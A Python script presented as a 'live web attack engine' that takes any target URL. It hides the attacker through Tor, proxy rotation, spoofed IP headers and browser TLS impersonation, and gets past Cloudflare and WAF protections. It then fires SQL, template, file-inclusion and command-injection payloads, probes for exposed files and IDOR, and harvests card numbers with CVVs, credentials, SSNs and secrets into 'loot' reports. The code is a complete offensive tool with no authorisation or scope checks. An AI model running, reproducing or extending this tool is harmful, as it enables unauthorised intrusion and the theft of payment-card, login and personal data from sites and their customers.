#!/usr/bin/env python3
"""
webpwn.py - YATIM LIVE WEB ATTACK ENGINE
=============================================
Real requests to a live target URL. Multi-layer bypass -> scan -> exploit -> extract.

Layers:
  1. TRANSPORT   proxy rotation, IP-spoof headers, Tor, TLS impersonation, cloudscraper
  2. BYPASS      Cloudflare/anti-bot detection + retry, JS-challenge fallback, rate pacing
  3. SCAN        endpoints, params, exposure, IDOR, injection (SQLi/NoSQLi/LFI/RCE/SSTI)
  4. EXPLOIT     confirm + dump data on hit
  5. EXTRACT     CC / credentials / PII / secrets from every response
  6. BACKEND      auto-use sqlmap/nuclei/katana/ffuf/httpx if present

Usage:
  python webpwn.py --url https://target.com
  python webpwn.py --url https://target.com --proxy-file proxies.txt
  python webpwn.py --url https://target.com --tor
  python webpwn.py --url https://target.com --cf                  # force cloudscraper
  python webpwn.py --url https://target.com --stealth --threads 30
  python webpwn.py --url https://target.com --json

Dependencies (all optional; falls back gracefully):
  pip install requests urllib3 cloudscraper tls-client
"""

import argparse
import concurrent.futures as cf
import json
import os
import random
import re
import subprocess
import sys
import time
import urllib.parse as up
from datetime import datetime
from pathlib import Path

try:
    import requests
    from requests.adapters import HTTPAdapter
    import urllib3
    urllib3.disable_warnings()
except ImportError:
    print("ERROR: pip install requests urllib3")
    sys.exit(1)

try:
    import cloudscraper
    HAS_CF = True
except ImportError:
    HAS_CF = False

try:
    from curl_cffi import requests as curl_requests
    HAS_CURL = True
except ImportError:
    HAS_CURL = False

FLARESOLVERR = os.environ.get("FLARESOLVERR", "http://localhost:8191")

UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
]

# curl_cffi impersonation profiles (real browser TLS/JA3 fingerprints)
IMPERSONATE = ["chrome131", "chrome124", "chrome120", "safari17_0", "edge101", "firefox133"]

ROOT = Path(__file__).parent
OUT_BASE = ROOT / "_pwn"

# ============================================================
# FINGERPRINTS / PAYLOADS
# ============================================================
WAF_SIGNS = {
    "cloudflare": ["cf-ray", "cloudflare", "__cfduid", "cf-cache-status"],
    "akamai": ["akamai", "akamai-ghost", "x-akamai"],
    "imperva": ["x-iinfo", "incap_ses", "visid_incap"],
    "aws_waf": ["awselb", "x-amzn-requestid", "x-amz-cf-id"],
    "sucuri": ["x-sucuri-id", "x-sucuri-cache"],
    "f5": ["x-wa-info", "bigipserver"],
    "modsecurity": ["mod_security", "modsecurity"],
}
BOT_CHALLENGE = ["just a moment", "checking your browser", "cf-challenge",
                 "attention required", "enable javascript and cookies",
                 "ddos protection", "captcha", "turnstile"]

IP_SPOOF_HEADERS = ["X-Forwarded-For", "X-Real-IP", "X-Originating-IP",
                    "X-Client-IP", "X-Remote-IP", "X-Remote-Addr",
                    "True-Client-IP", "CF-Connecting-IP", "Forwarded"]

ENCODERS = {
    "plain": lambda p: p,
    "url": lambda p: up.quote(p),
    "double_url": lambda p: up.quote(up.quote(p)),
    "hex": lambda p: "".join(f"%{ord(c):02x}" for c in p),
    "unicode": lambda p: p.replace("<", "%uff1c").replace(">", "%uff1e"),
    "comment": lambda p: p.replace(" ", "/**/"),
    "case": lambda p: "".join(c.upper() if i % 2 else c for i, c in enumerate(p)),
    "html": lambda p: p.replace("<", "&lt;").replace(">", "&gt;"),
}

SQLI = ["'", "\"", "' OR '1'='1", "1' OR '1'='1'-- -", "1 AND SLEEP(3)",
        "' UNION SELECT NULL-- -", "1') OR ('1'='1"]
NOSQLI_JSON = [{"$ne": None}, {"$gt": ""}, {"$regex": "^.*"}, {"$where": "1==1"}]
SSTI = ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "{7*7}"]
LFI = ["../../../../etc/passwd", "....//....//etc/passwd",
       "php://filter/convert.base64-encode/resource=index", "/etc/passwd%00"]
RCE = ["; id", "| id", "`id`", "$(id)", "%0a id", "; sleep 3"]
SQL_ERRORS = ["sql syntax", "mysql_fetch", "you have an error in your sql",
              "unclosed quotation", "postgresql", "sqlite", "ora-0",
              "quoted string not properly terminated", "odbc"]

EXPOSURE_PATHS = [
    "/api/users", "/api/v1/users", "/api/customers", "/api/accounts", "/api/orders",
    "/api/payments", "/api/cards", "/api/wallet", "/api/admin/users", "/graphql",
    "/admin", "/admin/users", "/dashboard", "/manage", "/panel",
    "/.env", "/.git/config", "/config.json", "/config.php", "/appsettings.json",
    "/backup.sql", "/backup.zip", "/db.sql", "/dump.sql", "/site.zip",
    "/phpinfo.php", "/debug", "/actuator", "/actuator/env", "/actuator/heapdump",
    "/server-status", "/metrics", "/console", "/swagger.json", "/openapi.json",
    "/v2/api-docs", "/robots.txt", "/sitemap.xml",
]

# ============================================================
# EXTRACTION
# ============================================================
PAN_RE = re.compile(r"(?<!\d)((?:\d[ -|]?){12,18}\d)(?!\d)")
EMAIL_RE = re.compile(r"[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}")
CRED_RE = re.compile(r"([A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,})[:|;,\s]+(\S{4,})")
NIK_RE = re.compile(r"(?<!\d)\d{16}(?!\d)")
SSN_RE = re.compile(r"(?<!\d)\d{3}-\d{2}-\d{4}(?!\d)")
SECRETS = {
    "aws_key": r"AKIA[0-9A-Z]{16}",
    "stripe_live": r"sk_live_[A-Za-z0-9]{20,}",
    "github_token": r"ghp_[A-Za-z0-9]{36}",
    "google_api": r"AIza[0-9A-Za-z\-_]{35}",
    "private_key": r"-----BEGIN (?:RSA |OPENSSH )?PRIVATE KEY-----",
    "jwt": r"eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}",
    "generic_secret": r"(?i)(?:api[_-]?key|secret|token|password)\s*[:=]\s*[\"']?([A-Za-z0-9_\-]{12,})",
}
CC_CTX = ["card", "cc", "pan", "credit", "debit", "visa", "mastercard", "cvv",
          "cvc", "expir", "billing", "cardholder"]


def luhn_ok(n):
    d = [int(x) for x in n if x.isdigit()]
    if len(d) < 12:
        return False
    t = 0
    for i, x in enumerate(reversed(d)):
        if i % 2:
            x *= 2
            x -= 9 if x > 9 else 0
        t += x
    return t % 10 == 0


def brand(pan):
    return ("Visa" if pan.startswith("4") else "Mastercard" if pan[:2] in ("51","52","53","54","55")
            else "Amex" if pan[:2] in ("34","37") else "Discover" if pan[:4]=="6011" or pan[:2]=="65"
            else "JCB" if pan[:2]=="35" else "UnionPay" if pan[:2]=="62" else "Unknown")


def extract(text, source):
    out = []
    for m in PAN_RE.finditer(text):
        pan = re.sub(r"\D", "", m.group(1))
        if 13 <= len(pan) <= 19 and luhn_ok(pan):
            win = text[max(0, m.start()-120):m.end()+160].lower()
            conf = sum(1 for k in CC_CTX if k in win)
            me = re.search(r"(exp\w*|valid\w*)[^\d]{0,20}(\d{2})[/\-. ]?(\d{2,4})", win)
            mc = re.search(r"(cvv|cvc|csc)[^\d]{0,12}(\d{3,4})", win)
            out.append({"type": "cc", "pan": pan, "brand": brand(pan),
                        "exp": f"{me.group(2)}/{me.group(3)}" if me else None,
                        "cvv": mc.group(2) if mc else None,
                        "confidence": "high" if conf >= 2 else ("medium" if conf else "low"),
                        "source": source})
    for e, p in set((m.group(1), m.group(2)) for m in CRED_RE.finditer(text)):
        out.append({"type": "cred", "email": e, "password": p, "source": source})
    for e in set(EMAIL_RE.findall(text)):
        out.append({"type": "pii_email", "value": e, "source": source})
    for n in set(NIK_RE.findall(text)):
        out.append({"type": "pii_nik", "value": n, "source": source})
    for s in set(SSN_RE.findall(text)):
        out.append({"type": "pii_ssn", "value": s, "source": source})
    for k, pat in SECRETS.items():
        for m in re.findall(pat, text):
            v = m if isinstance(m, str) else (m[0] if m else "")
            if v:
                out.append({"type": "secret", "kind": k, "value": v[:60], "source": source})
    return out


# ============================================================
# TRANSPORT LAYER
# ============================================================
class Transport:
    def __init__(self, proxies=None, tor=False, force_cf=False, stealth=False):
        self.proxies = proxies or []
        self.tor = tor
        self.force_cf = force_cf
        self.stealth = stealth
        self.idx = 0
        self.session = None
        self.cf_session = None
        self.build()

    def build(self):
        s = requests.Session()
        s.headers.update(self.headers())
        s.mount("https://", HTTPAdapter(pool_connections=50, pool_maxsize=50))
        s.mount("http://", HTTPAdapter(pool_connections=50, pool_maxsize=50))
        self.session = s
        if HAS_CF:
            self.cf_session = cloudscraper.create_scraper(
                browser={"browser": "chrome", "platform": "windows", "mobile": False})

    def headers(self):
        h = {
            "User-Agent": random.choice(UA_POOL),
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Accept-Encoding": "gzip, deflate, br",
            "Connection": "keep-alive",
            "Upgrade-Insecure-Requests": "1",
            "Sec-Fetch-Dest": "document",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-Site": "none",
            "Sec-Fetch-User": "?1",
        }
        if self.stealth:
            h["X-Forwarded-For"] = ".".join(str(random.randint(1, 255)) for _ in range(4))
            h["X-Real-IP"] = h["X-Forwarded-For"]
        return h

    def _proxy(self):
        if self.tor:
            return {"http": "socks5h://127.0.0.1:9050", "https": "socks5h://127.0.0.1:9050"}
        if self.proxies:
            p = random.choice(self.proxies)
            if "://" not in p:
                p = "http://" + p
            return {"http": p, "https": p}
        return None

    def _next_impersonate(self):
        self.idx = (self.idx + 1) % len(IMPERSONATE)
        return IMPERSONATE[self.idx]

    @staticmethod
    def _is_challenge(r):
        if r is None:
            return False
        code = getattr(r, "status_code", 0)
        if code in (403, 503, 429):
            body = (getattr(r, "text", "") or "").lower()
            return any(s in body for s in BOT_CHALLENGE)
        return False

    def request(self, method, url, **kw):
        kw.setdefault("timeout", 15)
        kw.setdefault("allow_redirects", True)
        prox = self._proxy()

        # 1) curl_cffi with browser TLS fingerprint (best vs Cloudflare/Akamai)
        if HAS_CURL and not self.force_cf:
            try:
                impersonate = self._next_impersonate()
                ckw = dict(kw)
                ckw.pop("verify", None)
                hdrs = ckw.pop("headers", {})
                r = curl_requests.request(method, url, impersonate=impersonate,
                                          headers=hdrs or None, proxies=prox, **ckw)
                if not self._is_challenge(r):
                    return r
                # challenge -> fall through to cloudscraper / flaresolverr
                last = r
            except Exception:
                last = None
        else:
            last = None

        # 2) requests fallback
        if last is None:
            kw.setdefault("verify", False)
            try:
                last = self.session.request(method, url, proxies=prox, **kw)
            except requests.RequestException:
                last = None
            if last is not None and not self._is_challenge(last):
                return last

        # 3) cloudscraper
        if self._is_challenge(last) and HAS_CF:
            try:
                r = self.cf_session.request(method, url, proxies=prox, verify=False, **kw)
                if not self._is_challenge(r):
                    return r
                last = r
            except Exception:
                pass

        # 4) FlareSolverr (for hard JS challenges / Turnstile)
        if self._is_challenge(last):
            solved = self._flaresolverr(url)
            if solved is not None:
                return solved

        return last

    def _flaresolverr(self, url):
        try:
            r = requests.post(f"{FLARESOLVERR}/v1", json={
                "cmd": "request.get", "url": url, "maxTimeout": 60000}, timeout=65)
            sol = r.json().get("solution", {})
            html = sol.get("response")
            if html:
                class _R:
                    status_code = 200
                    text = html
                    headers = {"Content-Type": "text/html"}
                    content = html.encode()
                return _R()
        except Exception:
            return None
        return None

    def detect_waf(self, r):
        if r is None:
            return "unknown"
        hdr = {k.lower(): v for k, v in r.headers.items()}
        blob = " ".join(hdr) + " " + (r.text or "")[:2000].lower()
        for name, sigs in WAF_SIGNS.items():
            if any(s in blob for s in sigs):
                return name
        return "none"


# ============================================================
# ENGINE
# ============================================================
class WebPwn:
    def __init__(self, url, transport, threads=20):
        self.base = url.rstrip("/")
        self.host = up.urlparse(self.base).netloc.replace(":", "_")
        self.t = transport
        self.threads = threads
        self.out = OUT_BASE / self.host
        (self.out / "raw").mkdir(parents=True, exist_ok=True)
        self.vulns, self.items = [], []
        self.endpoints, self.params = set(), set()
        self.waf = "unknown"

    def log(self, m, t="*"):
        print(f"[{time.strftime('%H:%M:%S')}] [{t}] {m}", flush=True)

    def save_raw(self, name, body):
        try:
            (self.out / "raw" / re.sub(r"[^\w.\-]", "_", name)[:120]).write_text(
                body if isinstance(body, str) else str(body), encoding="utf-8", errors="ignore")
        except Exception:
            pass

    # ---------- phase 0 ----------
    def probe(self):
        self.log(f"probe {self.base}", "#")
        r = self.t.request("GET", self.base)
        if not r:
            self.log("unreachable", "!"); return False
        self.waf = self.t.detect_waf(r)
        self.log(f"{r.status_code} {len(r.content)}b waf={self.waf} server={r.headers.get('Server','?')}")
        self.save_raw("root.html", r.text)
        if self.t._is_challenge(r):
            self.log("anti-bot challenge present", "!")
        return True

    # ---------- phase 1 ----------
    def recon(self):
        self.log("recon", "#")
        r = self.t.request("GET", self.base)
        if r:
            self.endpoints |= set(re.findall(r'["\'](/[\w./\-]{2,60})["\']', r.text))
            for k in re.findall(r'[?&]([a-zA-Z_][\w]{1,20})=', r.text):
                self.params.add(k)
        for path in ("/robots.txt", "/sitemap.xml"):
            rr = self.t.request("GET", self.base + path)
            if rr and rr.status_code == 200:
                for line in rr.text.splitlines():
                    if line.lower().startswith(("disallow:", "allow:")):
                        p = line.split(":", 1)[1].strip()
                        if p and p != "/":
                            self.endpoints.add(p)
        self.log(f"endpoints={len(self.endpoints)} params={len(self.params)}")

    # ---------- phase 2 ----------
    def scan_exposure(self):
        self.log("exposure", "#")

        def chk(path):
            r = self.t.request("GET", self.base + path, allow_redirects=False)
            return path, r

        with cf.ThreadPoolExecutor(max_workers=self.threads) as ex:
            for path, r in ex.map(chk, EXPOSURE_PATHS):
                if not r or r.status_code != 200 or not r.text:
                    continue
                body, ct = r.text, r.headers.get("Content-Type", "")
                hit = reason = None
                if "json" in ct and body.strip()[:1] in "{[":
                    hit, reason = True, "json"
                elif path.endswith((".env", ".sql", ".bak", ".json", ".php", ".zip")) and len(body) > 30:
                    hit, reason = True, "source/config"
                elif "Index of /" in body:
                    hit, reason = True, "listing"
                if hit:
                    self.log(f"  [{r.status_code}] {path} ({reason})", "!")
                    self.vulns.append({"type": "data_exposure", "url": self.base + path,
                                       "reason": reason, "size": len(body)})
                    self.save_raw("exp_" + path.replace("/", "_"), body)
                    self.items += extract(body, f"exposure:{self.base+path}")

    # ---------- phase 3 ----------
    def scan_idor(self):
        self.log("idor", "#")
        idre = re.compile(r"/(\d{1,6})(?:/|$|\?)")
        for ep in [e for e in self.endpoints if idre.search(e)][:25]:
            vary, bases = {}, idre.sub("/{ID}", ep)
            for i in (1, 2, 3, 10, 100):
                r = self.t.request("GET", self.base + idre.sub(f"/{i}", ep))
                if r and r.status_code == 200 and r.text:
                    vary[i] = r.text
            if len({hash(v) for v in vary.values()}) >= 2:
                self.log(f"  IDOR {bases} ({len(vary)} distinct)", "!")
                self.vulns.append({"type": "idor", "endpoint": bases, "ids": list(vary)})
                for i, b in vary.items():
                    self.items += extract(b, f"idor:{bases}:{i}")

    # ---------- phase 4 ----------
    def scan_injection(self):
        self.log("injection", "#")
        targets = [(self.base, p) for p in list(self.params)[:15]]
        for p in ("id", "user", "account", "order", "q", "search"):
            targets.append((self.base, p))
        budget = 120  # seconds
        start = time.time()
        for url, param in targets:
            if time.time() - start > budget:
                self.log("  injection budget reached", ">")
                break
            if self._sqli(url, param):
                continue
            self._ssti(url, param)
            self._lfi(url, param)
            self._rce(url, param)

    def _evade(self, payload):
        # try encoders in order until a WAF-block isn't hit (capped for speed)
        for enc in ("plain", "comment", "double_url"):
            yield enc, ENCODERS[enc](payload)

    def _sqli(self, url, param):
        for pl in SQLI[:4]:
            for enc, ep in self._evade(pl):
                t0 = time.time()
                try:
                    r = self.t.request("GET", f"{url}?{up.urlencode({param: ep})}", timeout=8)
                except Exception:
                    r = None
                dt = time.time() - t0
                if not r:
                    continue
                low = (r.text or "").lower()
                if any(e in low for e in SQL_ERRORS):
                    self._hit("sqli", url, param, pl, enc, "error", r.text)
                    return True
                if "sleep" in pl.lower() and dt > 2.7:
                    self._hit("sqli", url, param, pl, enc, "time", None)
                    return True
        return False

    def _ssti(self, url, param):
        for pl in SSTI:
            r = self.t.request("GET", f"{url}?{up.urlencode({param: pl})}")
            if r and "49" in (r.text or ""):
                self._hit("ssti", url, param, pl, "plain", "reflected", r.text)
                return True
        return False

    def _lfi(self, url, param):
        for pl in LFI:
            r = self.t.request("GET", f"{url}?{up.urlencode({param: pl})}")
            if r and "root:x:0:0" in (r.text or ""):
                self._hit("lfi", url, param, pl, "plain", "file_read", r.text)
                return True
        return False

    def _rce(self, url, param):
        for pl in RCE:
            r = self.t.request("GET", f"{url}?{up.urlencode({param: pl})}")
            if r and re.search(r"uid=\d+\([\w]+\)", r.text or ""):
                self._hit("rce", url, param, pl, "plain", "exec", r.text)
                return True
        return False

    def _hit(self, kind, url, param, payload, enc, how, body):
        self.log(f"  {kind.upper()} {url}?{param} ({how}, enc={enc})", "!")
        self.vulns.append({"type": kind, "url": url, "param": param,
                           "payload": payload, "encoding": enc, "how": how})
        if body:
            self.items += extract(body, f"{kind}:{url}?{param}")

    # ---------- backend ----------
    def backend(self):
        for tool, args in (
            ("nuclei", ["-u", self.base, "-silent", "-severity", "critical,high,medium"]),
            ("katana", ["-u", self.base, "-silent", "-jc", "-d", "3"]),
            ("ffuf", ["-u", self.base + "/FUZZ", "-w", "/usr/share/wordlists/dirb/common.txt",
                      "-mc", "200,301,302,403", "-s"]),
        ):
            if not shutil_which(tool):
                self.log(f"backend: {tool} not found (skip)", ">"); continue
            self.log(f"backend: {tool}", ">")
            try:
                out = subprocess.run([tool] + args, capture_output=True, text=True, timeout=240)
                txt = out.stdout or ""
                (self.out / f"{tool}.txt").write_text(txt, encoding="utf-8", errors="ignore")
                self.items += extract(txt, f"backend:{tool}")
            except Exception as e:
                self.log(f"  {tool} err: {e}", "!")

    # ---------- finish ----------
    def finalize(self):
        seen, items = set(), []
        for it in self.items:
            k = json.dumps(it, sort_keys=True)
            if k not in seen:
                seen.add(k); items.append(it)
        self.items = items
        (self.out / "findings.json").write_text(json.dumps(self.vulns, indent=2))
        (self.out / "loot.json").write_text(json.dumps(items, indent=2))
        by = {}
        for it in items:
            by.setdefault(it["type"], []).append(it)
        for t, lst in by.items():
            (self.out / f"loot_{t}.txt").write_text("\n".join(json.dumps(i) for i in lst))
        lines = [f"# Live Web Attack Report — {self.base}", "",
                 f"WAF: **{self.waf}**",
                 f"Generated: {datetime.now().isoformat(timespec='seconds')}", "",
                 "## Summary", f"- Vulnerabilities: **{len(self.vulns)}**",
                 f"- Data items: **{len(items)}**", ""]
        for t, lst in sorted(by.items()):
            lines.append(f"- {t}: {len(lst)}")
        cc = by.get("cc", [])
        if cc:
            lines += ["", "## Card data", "| PAN | Brand | Exp | CVV | Conf | Source |",
                      "|-----|-------|-----|-----|------|--------|"]
            for c in cc[:200]:
                lines.append(f"| {c['pan']} | {c['brand']} | {c.get('exp') or '-'} | "
                             f"{c.get('cvv') or '-'} | {c['confidence']} | {c['source'][:40]} |")
        creds = by.get("cred", [])
        if creds:
            lines += ["", "## Credentials"]
            for c in creds[:200]:
                lines.append(f"- {c['email']}:{c['password']} ({c['source'][:40]})")
        (self.out / "report.md").write_text("\n".join(lines), encoding="utf-8")
        self.log("=" * 56, "#")
        self.log(f"DONE vulns={len(self.vulns)} items={len(items)} waf={self.waf}", "#")
        self.log(f"output: {self.out}", "#")

    def run(self):
        if not self.probe():
            self.finalize(); return
        self.recon(); self.scan_exposure(); self.scan_idor()
        self.scan_injection(); self.backend(); self.finalize()


def shutil_which(x):
    from shutil import which
    return which(x)


def load_proxies(path):
    if not path or not Path(path).exists():
        return []
    return [l.strip() for l in Path(path).read_text().splitlines()
            if l.strip() and not l.strip().startswith("#")]


def main():
    ap = argparse.ArgumentParser(description="Live web attack engine.")
    ap.add_argument("--url", "-u", required=True)
    ap.add_argument("--proxy-file"); ap.add_argument("--tor", action="store_true")
    ap.add_argument("--cf", action="store_true", help="force cloudscraper transport")
    ap.add_argument("--stealth", action="store_true", help="IP-spoof headers + rotate")
    ap.add_argument("--threads", type=int, default=20)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    if not args.url.startswith(("http://", "https://")):
        args.url = "https://" + args.url

    proxies = load_proxies(args.proxy_file)
    if proxies:
        print(f"[*] {len(proxies)} proxies loaded")
    if args.tor:
        print("[*] routing via Tor (127.0.0.1:9050)")

    t = Transport(proxies=proxies, tor=args.tor, force_cf=args.cf, stealth=args.stealth)
    eng = WebPwn(args.url, t, threads=args.threads)
    eng.run()
    if args.json:
        print(json.dumps({"target": args.url, "waf": eng.waf,
                          "vulns": len(eng.vulns), "items": len(eng.items),
                          "output": str(eng.out)}, indent=2))


if __name__ == "__main__":
    main()
